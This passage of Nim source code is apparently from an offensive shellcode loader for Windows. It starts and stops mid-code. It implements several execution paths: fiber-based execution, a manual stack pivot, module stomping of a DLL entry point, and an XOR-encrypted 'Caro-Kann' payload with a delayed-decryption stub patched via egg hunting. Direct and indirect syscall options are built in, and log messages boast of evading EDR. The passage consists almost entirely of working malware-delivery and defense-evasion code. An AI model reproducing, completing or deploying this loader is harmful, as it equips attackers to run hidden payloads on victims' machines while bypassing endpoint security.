        let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
        if stubAddr == nil:
          when defined(VERBOSE):
            echo "[-] Caro-Kann XOR2 setup failed"
          return false

        when defined(VERBOSE):
          echo &"[+] Caro-Kann stub ready at 0x{cast[uint64](stubAddr):X} ({stubSize} bytes)"

        var fiberStackAddr: PVOID = nil
        var fiberStackSize: SIZE_T = 65536

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let stackStatus = NtAllocateVirtualMemory(
            cast[HANDLE](-1),
            addr fiberStackAddr,
            0,
            addr fiberStackSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if stackStatus != 0:
            when defined(VERBOSE):
              echo &"[-] Stack allocation failed: {stackStatus:#x}"
            return false
        else:
          fiberStackAddr = VirtualAlloc(nil, fiberStackSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if fiberStackAddr == nil:
            when defined(VERBOSE):
              echo "[-] Stack allocation failed"
            return false

        when defined(VERBOSE):
          echo &"[+] Manual fiber stack allocated at 0x{cast[ByteAddress](fiberStackAddr):X}"

        var ctx: ManualFiberContext
        ctx.targetRsp = cast[uint64](fiberStackAddr) + cast[uint64](fiberStackSize) - 8
        ctx.targetRip = cast[uint64](stubAddr)

        when defined(VERBOSE):
          echo "[*] Executing manual fiber switch to Caro-Kann XOR2 stub (stack pivot)..."
          echo &"[*] Target RSP: 0x{ctx.targetRsp:X}"
          echo &"[*] Target RIP: 0x{ctx.targetRip:X} (Caro-Kann XOR2 stub)"
          echo &"[*] Stub will sleep {CARO_SLEEP_MS}ms, XOR decrypt, change to RX, then execute"

        manualFiberSwitch(addr ctx)
        return true

      # Manual Fibers + Module Stomping + Caro-Inline (ULTIMATE STEALTH!)
      when USE_MODULE_STOMPING:
        proc fibersManualModuleStompCaroInline(shellcode: seq[byte], dllPath: string, xorKey: uint32): bool =
          when defined(VERBOSE):
            echo "[*] === MANUAL FIBERS + MODULE STOMPING + CARO-INLINE (ULTIMATE STEALTH!) ==="
            echo "[*] NO WinAPI fiber calls + inline polymorphic stub + module stomping!"
            echo &"[*] DLL: {dllPath}"
            echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

          # STEP 1: Setup Caro-Inline (polymorphic stub)
          let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
          if stubAddr == nil:
            when defined(VERBOSE):
              echo "[-] Caro-Inline setup failed"
            return false

          when defined(VERBOSE):
            echo &"[+] Caro-Inline stub ready at 0x{cast[uint64](stubAddr):X} ({stubSize} bytes)"

          # STEP 2: Module stomping - map DLL and stomp entry point
          let (success, info) = moduleStompPrepare(dllPath, stubSize)
          if not success:
            when defined(VERBOSE):
              echo "[-] Module stomping preparation failed"
            return false

          when defined(VERBOSE):
            echo &"[+] DLL mapped successfully"
            echo &"[+] Entry point: 0x{cast[uint64](info.entryPoint):X}"

          # STEP 3: Write polymorphic stub to DLL entry point
          var oldProtect: DWORD
          if VirtualProtect(info.entryPoint, SIZE_T(stubSize), PAGE_READWRITE, addr oldProtect) == 0:
            when defined(VERBOSE):
              echo "[-] Failed to change entry point protection"
            return false

          copyMem(info.entryPoint, stubAddr, stubSize)

          var dummy: DWORD
          discard VirtualProtect(info.entryPoint, SIZE_T(stubSize), oldProtect, addr dummy)

          when defined(VERBOSE):
            echo &"[+] Wrote {stubSize} bytes of polymorphic stub to {dllPath} entry point"

          # STEP 4: Allocate manual fiber stack
          var fiberStackAddr: PVOID = nil
          var fiberStackSize: SIZE_T = 65536

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let stackStatus = NtAllocateVirtualMemory(
              cast[HANDLE](-1),
              addr fiberStackAddr,
              0,
              addr fiberStackSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if stackStatus != 0:
              when defined(VERBOSE):
                echo &"[-] Manual fiber stack allocation failed: {stackStatus:#x}"
              return false
          else:
            fiberStackAddr = VirtualAlloc(nil, fiberStackSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if fiberStackAddr == nil:
              when defined(VERBOSE):
                echo "[-] Manual fiber stack allocation failed"
              return false

          when defined(VERBOSE):
            echo &"[+] Manual fiber stack allocated at 0x{cast[ByteAddress](fiberStackAddr):X}"

          # STEP 5: Setup manual fiber context and pivot
          var ctx: ManualFiberContext
          ctx.targetRsp = cast[uint64](fiberStackAddr) + cast[uint64](fiberStackSize) - 8
          ctx.targetRip = cast[uint64](info.entryPoint)  # Jump to stomped DLL entry point

          when defined(VERBOSE):
            echo "[*] Executing manual fiber switch to stomped DLL entry (ULTIMATE STEALTH!)..."
            echo &"[*] Target RSP: 0x{ctx.targetRsp:X}"
            echo &"[*] Target RIP: 0x{ctx.targetRip:X} ({dllPath} entry point)"
            echo &"[*] Stub will sleep {CARO_SLEEP_MS}ms, XOR decrypt, change to RX, then execute"
            echo "[*] NO CreateFiber/SwitchToFiber calls - pure assembly stack pivot!"

          manualFiberSwitch(addr ctx)
          return true

    # Manual Fibers + Normal Caro-Kann (Egg-Patched Stub)
    when USE_CARO_KANN:
      proc fibersManualCaroKann(shellcode: seq[byte], xorKey: uint32): bool =
        when defined(VERBOSE):
          echo "[*] Starting MANUAL Fibers + Caro-Kann execution (ULTIMATE STEALTH!)..."
          echo "[*] NO WinAPI fiber calls + encrypted payload + time-delayed decryption"
          echo "[*] Pure assembly stack pivot - completely invisible to EDR!"

        # Step 1: XOR encrypt the shellcode
        when defined(VERBOSE):
          echo &"[*] Encrypting shellcode with XOR key: 0x{xorKey:08X}"

        var encryptedPayload = newSeq[byte](shellcode.len)
        let keyBytes = cast[ptr UncheckedArray[byte]](unsafeAddr xorKey)

        for i in 0 ..< shellcode.len:
          encryptedPayload[i] = shellcode[i] xor keyBytes[i mod 4]

        when defined(VERBOSE):
          echo &"[+] Shellcode encrypted ({shellcode.len} bytes)"

        # Step 2: Load Caro-Kann decryptor stub
        when defined(VERBOSE):
          echo "[*] Loading Caro-Kann decryptor stub..."

        var caroStub = loadCaroKannStub()

        when defined(VERBOSE):
          echo &"[+] Caro-Kann stub loaded ({caroStub.len} bytes)"

        # Step 3: Allocate RW memory for encrypted shellcode
        when defined(VERBOSE):
          echo "[*] Allocating RW memory for encrypted shellcode..."

        var encryptedAddr: PVOID = nil
        var encryptedSize: SIZE_T = cast[SIZE_T](encryptedPayload.len)

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let status1 = NtAllocateVirtualMemory(
            cast[HANDLE](-1),
            addr encryptedAddr,
            0,
            addr encryptedSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if status1 != 0:
            when defined(VERBOSE):
              echo &"[-] NtAllocateVirtualMemory failed: {status1:#x}"
            return false
        else:
          encryptedAddr = VirtualAlloc(
            nil,
            encryptedSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if encryptedAddr == nil:
            when defined(VERBOSE):
              echo "[-] VirtualAlloc failed"
            return false

        when defined(VERBOSE):
          echo &"[+] Encrypted memory allocated at 0x{cast[ByteAddress](encryptedAddr):X}"

        # Step 4: Write encrypted shellcode
        copyMem(encryptedAddr, unsafeAddr encryptedPayload[0], encryptedPayload.len)

        # Step 5: Patch Caro-Kann stub (6 eggs)
        patchCaroKannStub(caroStub, encryptedAddr, shellcode.len, xorKey)

        # Step 6: Allocate RW memory for patched stub
        var stubAddr: PVOID = nil
        var stubSize: SIZE_T = cast[SIZE_T](caroStub.len)

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let status2 = NtAllocateVirtualMemory(
            cast[HANDLE](-1),
            addr stubAddr,
            0,
            addr stubSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if status2 != 0:
            when defined(VERBOSE):
              echo &"[-] NtAllocateVirtualMemory failed: {status2:#x}"
            VirtualFree(encryptedAddr, 0, MEM_RELEASE)
            return false
        else:
          stubAddr = VirtualAlloc(nil, stubSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if stubAddr == nil:
            when defined(VERBOSE):
              echo "[-] VirtualAlloc failed"
            VirtualFree(encryptedAddr, 0, MEM_RELEASE)
            return false

        # Step 7: Write patched stub
        copyMem(stubAddr, unsafeAddr caroStub[0], caroStub.len)

        # Step 8: Change stub to RX
        var oldProtect: ULONG
        var protectSize: SIZE_T = stubSize
        var protectAddr: PVOID = stubAddr

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let status3 = NtProtectVirtualMemory(
            cast[HANDLE](-1),
            addr protectAddr,
            addr protectSize,
            PAGE_EXECUTE_READ,
            addr oldProtect
          )
          if status3 != 0:
            when defined(VERBOSE):
              echo &"[-] NtProtectVirtualMemory failed: {status3:#x}"
            VirtualFree(encryptedAddr, 0, MEM_RELEASE)
            VirtualFree(stubAddr, 0, MEM_RELEASE)
            return false
        else:
          if VirtualProtect(stubAddr, stubSize, PAGE_EXECUTE_READ, addr oldProtect) == 0:
            when defined(VERBOSE):
              echo "[-] VirtualProtect failed"
            VirtualFree(encryptedAddr, 0, MEM_RELEASE)
            VirtualFree(stubAddr, 0, MEM_RELEASE)
            return false

        # Step 9: Allocate manual fiber stack
        var fiberStackAddr: PVOID = nil
        var fiberStackSize: SIZE_T = 65536

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let stackStatus = NtAllocateVirtualMemory(
            cast[HANDLE](-1),
            addr fiberStackAddr,
            0,
            addr fiberStackSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if stackStatus != 0:
            when defined(VERBOSE):
              echo &"[-] Stack allocation failed: {stackStatus:#x}"
            VirtualFree(encryptedAddr, 0, MEM_RELEASE)
            VirtualFree(stubAddr, 0, MEM_RELEASE)
            return false
        else:
          fiberStackAddr = VirtualAlloc(nil, fiberStackSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if fiberStackAddr == nil:
            when defined(VERBOSE):
              echo "[-] Stack allocation failed"
            VirtualFree(encryptedAddr, 0, MEM_RELEASE)
            VirtualFree(stubAddr, 0, MEM_RELEASE)
            return false

        when defined(VERBOSE):
          echo &"[+] Manual fiber stack allocated at 0x{cast[ByteAddress](fiberStackAddr):X}"

        # Step 10: Setup manual fiber context and pivot to Caro-Kann stub
        var ctx: ManualFiberContext
        ctx.targetRsp = cast[uint64](fiberStackAddr) + cast[uint64](fiberStackSize) - 8
        ctx.targetRip = cast[uint64](stubAddr)

        when defined(VERBOSE):
          echo "[*] Executing manual fiber switch to Caro-Kann stub (stack pivot)..."
          echo &"[*] Target RSP: 0x{ctx.targetRsp:X}"
          echo &"[*] Target RIP: 0x{ctx.targetRip:X} (Caro-Kann stub)"
          echo &"[*] Stub will sleep {CARO_SLEEP_MS}ms, decrypt, change to RX, then execute"

        manualFiberSwitch(addr ctx)
        return true

    # OLD Manual Fibers + Caro-Kann removed (replaced by XOR2 version above)

  when USE_FIBERS:
    # Plain Fibers execution - no encryption
    proc fibersExecute(shellcode: seq[byte]): bool =
      when defined(VERBOSE):
        echo "[*] Starting Fibers execution (user-mode threading)..."
        echo "[*] Fibers are invisible to kernel drivers (EDR blind spot!)"

      # Step 1: Convert current thread to fiber (prerequisite for scheduling)
      when defined(VERBOSE):
        echo "[*] Converting current thread to fiber..."

      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to convert thread to fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Thread converted to fiber successfully"

      # Step 2: Allocate memory for shellcode (RWX)
      when defined(VERBOSE):
        echo "[*] Allocating memory for shellcode..."

      var shellcodeAddr: PVOID = nil
      var shellcodeSize: SIZE_T = cast[SIZE_T](shellcode.len)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status = NtAllocateVirtualMemory(
          cast[HANDLE](-1),
          addr shellcodeAddr,
          0,
          addr shellcodeSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_EXECUTE_READWRITE
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[-] NtAllocateVirtualMemory failed: {status:#x}"
          return false
      else:
        shellcodeAddr = VirtualAlloc(
          nil,
          shellcodeSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_EXECUTE_READWRITE
        )
        if shellcodeAddr == nil:
          when defined(VERBOSE):
            echo "[-] VirtualAlloc failed"
          return false

      when defined(VERBOSE):
        echo &"[+] Memory allocated at 0x{cast[ByteAddress](shellcodeAddr):X}"

      # Step 3: Copy shellcode to allocated memory
      when defined(VERBOSE):
        echo "[*] Writing shellcode to memory..."

      copyMem(shellcodeAddr, unsafeAddr shellcode[0], shellcode.len)

      when defined(VERBOSE):
        echo "[+] Shellcode written successfully"

      # Step 4: Create fiber pointing to shellcode
      when defined(VERBOSE):
        echo "[*] Creating fiber with shellcode as entry point..."

      let shellcodeFiber = CreateFiber(
        0,  # Default stack size
        cast[LPFIBER_START_ROUTINE](shellcodeAddr),
        nil  # No parameter
      )

      if shellcodeFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to create fiber"
        VirtualFree(shellcodeAddr, 0, MEM_RELEASE)
        return false

      when defined(VERBOSE):
        echo "[+] Fiber created successfully"

      # Step 5: Switch to fiber (execute shellcode)
      when defined(VERBOSE):
        echo "[*] Switching to fiber (shellcode execution begins)..."
        echo "[*] EDR kernel drivers CANNOT see this fiber switch!"

      SwitchToFiber(shellcodeFiber)

      # Note: If shellcode returns cleanly, execution continues here
      when defined(VERBOSE):
        echo "[+] Returned from fiber execution"

      # Cleanup
      DeleteFiber(shellcodeFiber)
      VirtualFree(shellcodeAddr, 0, MEM_RELEASE)

      when defined(VERBOSE):
        echo "[+] Fibers execution complete"

      return true

  when USE_FIBERS and USE_CARO_KANN:
    # Fibers + Caro-Kann execution - encrypted payload with time-delayed decryption
    proc fibersCaroKann(shellcode: seq[byte], xorKey: uint32): bool =
      when defined(VERBOSE):
        echo "[*] Starting Fibers + Caro-Kann execution (MAXIMUM STEALTH!)..."
        echo "[*] Combining user-mode threading + encrypted payload"

      # Step 1: XOR encrypt the shellcode
      when defined(VERBOSE):
        echo &"[*] Encrypting shellcode with XOR key: 0x{xorKey:08X}"

      var encryptedPayload = newSeq[byte](shellcode.len)
      let keyBytes = cast[ptr UncheckedArray[byte]](unsafeAddr xorKey)

      for i in 0 ..< shellcode.len:
        encryptedPayload[i] = shellcode[i] xor keyBytes[i mod 4]

      when defined(VERBOSE):
        echo &"[+] Shellcode encrypted ({shellcode.len} bytes)"

      # Step 2: Load Caro-Kann decryptor stub (1536 bytes)
      when defined(VERBOSE):
        echo "[*] Loading Caro-Kann decryptor stub..."

      var caroStub = loadCaroKannStub()

      when defined(VERBOSE):
        echo &"[+] Caro-Kann stub loaded ({caroStub.len} bytes)"

      # Step 3: Convert current thread to fiber
      when defined(VERBOSE):
        echo "[*] Converting current thread to fiber..."

      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to convert thread to fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Thread converted to fiber successfully"

      # Step 4: Allocate RW memory for encrypted shellcode
      when defined(VERBOSE):
        echo "[*] Allocating RW memory for encrypted shellcode..."

      var encryptedAddr: PVOID = nil
      var encryptedSize: SIZE_T = cast[SIZE_T](encryptedPayload.len)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status1 = NtAllocateVirtualMemory(
          cast[HANDLE](-1),
          addr encryptedAddr,
          0,
          addr encryptedSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE  # RW - stub will change to RX before execution
        )
        if status1 != 0:
          when defined(VERBOSE):
            echo &"[-] NtAllocateVirtualMemory failed: {status1:#x}"
          return false
      else:
        encryptedAddr = VirtualAlloc(
          nil,
          encryptedSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE  # RW - stub will change to RX before execution
        )
        if encryptedAddr == nil:
          when defined(VERBOSE):
            echo "[-] VirtualAlloc failed"
          return false

      when defined(VERBOSE):
        echo &"[+] Encrypted memory allocated at 0x{cast[ByteAddress](encryptedAddr):X}"

      # Step 5: Write encrypted shellcode
      copyMem(encryptedAddr, unsafeAddr encryptedPayload[0], encryptedPayload.len)

      # Step 6: Patch Caro-Kann stub with runtime values (4 eggs) - dynamic egg hunting
      when defined(VERBOSE):
        echo "[*] Patching Caro-Kann stub with runtime values..."

      # Find and patch Egg 1: 0x88 x 6 (shellcode address)
      var eggIndex = 0
      for i in 0..<(caroStub.len - 5):
        if caroStub[i] == 0x88 and caroStub[i+1] == 0x88 and caroStub[i+2] == 0x88 and
           caroStub[i+3] == 0x88 and caroStub[i+4] == 0x88 and caroStub[i+5] == 0x88:
          eggIndex = i
          when defined(VERBOSE):
            echo &"[*] Found Egg 1 (shellcode addr) at index: {i}"
          break

      if eggIndex > 0:
        copyMem(unsafeAddr caroStub[eggIndex], unsafeAddr encryptedAddr, 8)
        when defined(VERBOSE):
          echo "[+] Patched Egg 1 with encrypted shellcode address"

      # Find and patch Egg 2: 0x49 0xBA 0x00 x 8 0x41 0xFF 0xE2 (mov r10, addr; jmp r10)
      eggIndex = 0
      for i in 0..<(caroStub.len - 12):
        if caroStub[i] == 0x49 and caroStub[i+1] == 0xBA and
           caroStub[i+2] == 0x00 and caroStub[i+3] == 0x00 and caroStub[i+4] == 0x00 and
           caroStub[i+5] == 0x00 and caroStub[i+6] == 0x00 and caroStub[i+7] == 0x00 and
           caroStub[i+8] == 0x00 and caroStub[i+9] == 0x00 and
           caroStub[i+10] == 0x41 and caroStub[i+11] == 0xFF and caroStub[i+12] == 0xE2:
          eggIndex = i + 2  # 0x00 bytes start at position +2
          when defined(VERBOSE):
            echo &"[*] Found Egg 2 (jump addr) at index: {i}"
          break

      if eggIndex > 0:
        copyMem(unsafeAddr caroStub[eggIndex], unsafeAddr encryptedAddr, 8)
        when defined(VERBOSE):
          echo "[+] Patched Egg 2 with jump address"

      # Find and patch Egg 3: 0xDE 0xAD 0x10 0xAF (shellcode length as DWORD)
      eggIndex = 0
      for i in 0..<(caroStub.len - 3):
        if caroStub[i] == 0xDE and caroStub[i+1] == 0xAD and
           caroStub[i+2] == 0x10 and caroStub[i+3] == 0xAF:
          eggIndex = i
          when defined(VERBOSE):
            echo &"[*] Found Egg 3 (shellcode size) at index: {i}"
          break

      if eggIndex > 0:
        var size32: uint32 = cast[uint32](encryptedPayload.len)
        copyMem(unsafeAddr caroStub[eggIndex], unsafeAddr size32, 4)
        when defined(VERBOSE):
          echo &"[+] Patched Egg 3 with shellcode size: {encryptedPayload.len}"

      # Find and patch Egg 4: 0x14 0xFF 0x13 0xDE (XOR key as DWORD)
      eggIndex = 0
      for i in 0..<(caroStub.len - 3):
        if caroStub[i] == 0x14 and caroStub[i+1] == 0xFF and
           caroStub[i+2] == 0x13 and caroStub[i+3] == 0xDE:
          eggIndex = i
          when defined(VERBOSE):
            echo &"[*] Found Egg 4 (XOR key) at index: {i}"
          break

      if eggIndex > 0:
        copyMem(unsafeAddr caroStub[eggIndex], unsafeAddr xorKey, 4)
        when defined(VERBOSE):
          echo &"[+] Patched Egg 4 with XOR key: {xorKey:#x}"

      # Find and patch Egg 5: 0x11 x 8 (NtProtectVirtualMemory syscall stub address)
      eggIndex = 0
      for i in 0..<(caroStub.len - 7):
        if caroStub[i] == 0x11 and caroStub[i+1] == 0x11 and caroStub[i+2] == 0x11 and
           caroStub[i+3] == 0x11 and caroStub[i+4] == 0x11 and caroStub[i+5] == 0x11 and
           caroStub[i+6] == 0x11 and caroStub[i+7] == 0x11:
          eggIndex = i
          when defined(VERBOSE):
            echo &"[*] Found Egg 5 (NtProtectVirtualMemory stub) at index: {i}"
          break

      if eggIndex > 0:
        # Get NtProtectVirtualMemory syscall stub address
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let protectStubAddr = cast[pointer](NtProtectVirtualMemory)
          copyMem(unsafeAddr caroStub[eggIndex], unsafeAddr protectStubAddr, 8)
          when defined(VERBOSE):
            echo &"[+] Patched Egg 5 with NtProtectVirtualMemory stub: {cast[ByteAddress](protectStubAddr):X}"

      # Find and patch Egg 6: 0x22 x 8 (Sleep function address)
      eggIndex = 0
      for i in 0..<(caroStub.len - 7):
        if caroStub[i] == 0x22 and caroStub[i+1] == 0x22 and caroStub[i+2] == 0x22 and
           caroStub[i+3] == 0x22 and caroStub[i+4] == 0x22 and caroStub[i+5] == 0x22 and
           caroStub[i+6] == 0x22 and caroStub[i+7] == 0x22:
          eggIndex = i
          when defined(VERBOSE):
            echo &"[*] Found Egg 6 (Sleep function) at index: {i}"
          break

      if eggIndex > 0:
        # Get Sleep function address from kernel32.dll
        when defined(iatHashing):
          let sleepAddr = cast[pointer](getSleep())
        else:
          let kernel32 = GetModuleHandleA("kernel32.dll")
          let sleepAddr = GetProcAddress(kernel32, "Sleep")
        copyMem(unsafeAddr caroStub[eggIndex], unsafeAddr sleepAddr, 8)
        when defined(VERBOSE):
          echo &"[+] Patched Egg 6 with Sleep function: {cast[ByteAddress](sleepAddr):X}"

      when defined(VERBOSE):
        echo "[+] Caro-Kann stub patched with all runtime values"

      # Step 7: Allocate RW memory for patched Caro-Kann stub
      when defined(VERBOSE):
        echo "[*] Allocating RW memory for patched Caro-Kann stub..."

      var stubAddr: PVOID = nil
      var stubSize: SIZE_T = cast[SIZE_T](caroStub.len)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status2 = NtAllocateVirtualMemory(
          cast[HANDLE](-1),
          addr stubAddr,
          0,
          addr stubSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status2 != 0:
          when defined(VERBOSE):
            echo &"[-] NtAllocateVirtualMemory failed: {status2:#x}"
          VirtualFree(encryptedAddr, 0, MEM_RELEASE)
          return false
      else:
        stubAddr = VirtualAlloc(
          nil,
          stubSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if stubAddr == nil:
          when defined(VERBOSE):
            echo "[-] VirtualAlloc failed"
          VirtualFree(encryptedAddr, 0, MEM_RELEASE)
          return false

      when defined(VERBOSE):
        echo &"[+] Stub memory allocated at 0x{cast[ByteAddress](stubAddr):X}"

      # Step 8: Write patched Caro-Kann stub to RW memory
      copyMem(stubAddr, unsafeAddr caroStub[0], caroStub.len)

      when defined(VERBOSE):
        echo "[+] Patched stub written to memory"

      # Step 9: Change protection to RX (clean executable memory)
      var oldProtect: ULONG
      var protectSize: SIZE_T = stubSize
      var protectAddr: PVOID = stubAddr

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status3 = NtProtectVirtualMemory(
          cast[HANDLE](-1),
          addr protectAddr,
          addr protectSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        if status3 != 0:
          when defined(VERBOSE):
            echo &"[-] NtProtectVirtualMemory failed: {status3:#x}"
          VirtualFree(encryptedAddr, 0, MEM_RELEASE)
          VirtualFree(stubAddr, 0, MEM_RELEASE)
          return false
      else:
        if VirtualProtect(stubAddr, stubSize, PAGE_EXECUTE_READ, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo "[-] VirtualProtect failed"
          VirtualFree(encryptedAddr, 0, MEM_RELEASE)
          VirtualFree(stubAddr, 0, MEM_RELEASE)
          return false

      when defined(VERBOSE):
        echo "[+] Protected stub to RX (clean executable memory)"

      # Step 10: Create fiber pointing to Caro-Kann decryptor stub
      when defined(VERBOSE):
        echo "[*] Creating fiber with Caro-Kann stub as entry point..."

      let caroFiber = CreateFiber(
        0,  # Default stack size
        cast[LPFIBER_START_ROUTINE](stubAddr),
        nil  # No parameter
      )

      if caroFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to create fiber"
        VirtualFree(encryptedAddr, 0, MEM_RELEASE)
        VirtualFree(stubAddr, 0, MEM_RELEASE)
        return false

      when defined(VERBOSE):
        echo "[+] Fiber created successfully"

      # Step 11: Switch to fiber (Caro-Kann decryptor executes)
      when defined(VERBOSE):
        echo &"[*] Switching to fiber (Caro-Kann stub will sleep {CARO_SLEEP_MS}ms)..."
        echo "[*] EDR kernel drivers CANNOT see this fiber switch!"
        echo "[*] Memory scan evasion: RW encrypted blob + RX clean stub"

      SwitchToFiber(caroFiber)

      # Note: Caro-Kann stub will:
      # 1. Sleep for CARO_SLEEP_MS (default 10s)
      # 2. XOR decrypt shellcode in place
      # 3. Change memory protection to RX
      # 4. Jump to decrypted shellcode

      when defined(VERBOSE):
        echo "[+] Returned from fiber execution"

      # Cleanup
      DeleteFiber(caroFiber)
      VirtualFree(encryptedAddr, 0, MEM_RELEASE)
      VirtualFree(stubAddr, 0, MEM_RELEASE)

      when defined(VERBOSE):
        echo "[+] Fibers + Caro-Kann execution complete (MAXIMUM STEALTH!)"

      return true

  # Fibers + Module Stomping: Stomp entry point, execute via fiber (no CreateThread!)
  when USE_FIBERS and USE_MODULE_STOMPING:
    proc fibersModuleStomp(shellcode: seq[byte], dllPath: string): bool =
      ## Fibers + Module Stomping: Stomp entry point with shellcode, execute via fiber
      when defined(VERBOSE):
        echo "[*] Fibers + Module Stomping mode"
        echo &"[*] DLL: {dllPath}"
        echo "[*] EDR kernel drivers CANNOT see fiber switches (user-mode only!)"

      # Step 1: Convert current thread to fiber (prerequisite for scheduling)
      when defined(VERBOSE):
        echo "[*] Converting current thread to fiber..."

      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to convert thread to fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Thread converted to fiber successfully"

      # Step 2: Prepare Module Stomping (map DLL, get entry point)
      when defined(VERBOSE):
        echo &"[*] Mapping {dllPath} into current process..."

      let (success, info) = moduleStompPrepare(dllPath, shellcode.len)
      if not success:
        return false

      when defined(VERBOSE):
        echo &"[+] Mapped {dllPath} successfully"
        echo &"[+] Entry point at: {cast[int](info.entryPoint):#x}"

      # Step 3: Change entry point protection to RW
      var oldProtect: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len), PAGE_READWRITE, addr oldProtect) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
        return false

      # Step 4: Write shellcode to entry point
      copyMem(info.entryPoint, unsafeAddr shellcode[0], shellcode.len)

      when defined(VERBOSE):
        echo &"[+] Wrote {shellcode.len} bytes to {dllPath} entry point"

      # Step 5: Restore memory protection
      var dummy: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len), oldProtect, addr dummy) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
        return false

      when defined(VERBOSE):
        echo "[+] Entry point stomped with shellcode (memory attribution to combase.dll)"

      # Step 6: Create fiber pointing to stomped entry point
      when defined(VERBOSE):
        echo "[*] Creating fiber with stomped entry point as start address..."

      let shellcodeFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](info.entryPoint), nil)
      if shellcodeFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to create fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Fiber created successfully (points to combase.dll entry point)"

      # Step 7: Switch to fiber (shellcode executes from combase.dll via user-mode fiber!)
      when defined(VERBOSE):
        echo "[*] Switching to fiber (USER-MODE ONLY - EDR CANNOT SEE THIS!)..."
        echo "[*] Shellcode will execute from combase.dll memory space"

      SwitchToFiber(shellcodeFiber)

      when defined(VERBOSE):
        echo "[+] Returned from fiber execution"

      # Cleanup
      DeleteFiber(shellcodeFiber)

      when defined(VERBOSE):
        echo "[+] Fibers + Module Stomping complete (memory attribution + user-mode execution)"

      return true

  # Fibers + Module Stomping + Caro-Kann: ULTIMATE STEALTH!
  when USE_FIBERS and USE_MODULE_STOMPING and USE_CARO_KANN:
    proc fibersModuleStompCaroKann(shellcode: seq[byte], dllPath: string, xorKey: uint32): bool =
      ## Fibers + Module Stomping + Caro-Kann: Ultimate stealth combination
      when defined(VERBOSE):
        echo "[*] Fibers + Module Stomping + Caro-Kann mode (ULTIMATE STEALTH!)"
        echo &"[*] DLL: {dllPath}"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
        echo "[*] EDR kernel drivers CANNOT see fiber switches (user-mode only!)"

      # Step 1: Convert current thread to fiber
      when defined(VERBOSE):
        echo "[*] Converting current thread to fiber..."

      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to convert thread to fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Thread converted to fiber successfully"

      # Step 2: Load and patch Caro-Kann stub
      var stubData = loadCaroKannStub()
      when defined(VERBOSE):
        echo &"[*] Loaded Caro-Kann stub: {stubData.len} bytes"

      # Step 3: Encrypt shellcode
      var encryptedShellcode = xorEncrypt(shellcode, xorKey)

      when defined(VERBOSE):
        echo &"[*] XOR encrypted {shellcode.len} bytes of shellcode"

      # Step 4: Allocate RW memory for encrypted shellcode
      var payloadAddr: PVOID = nil
      var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

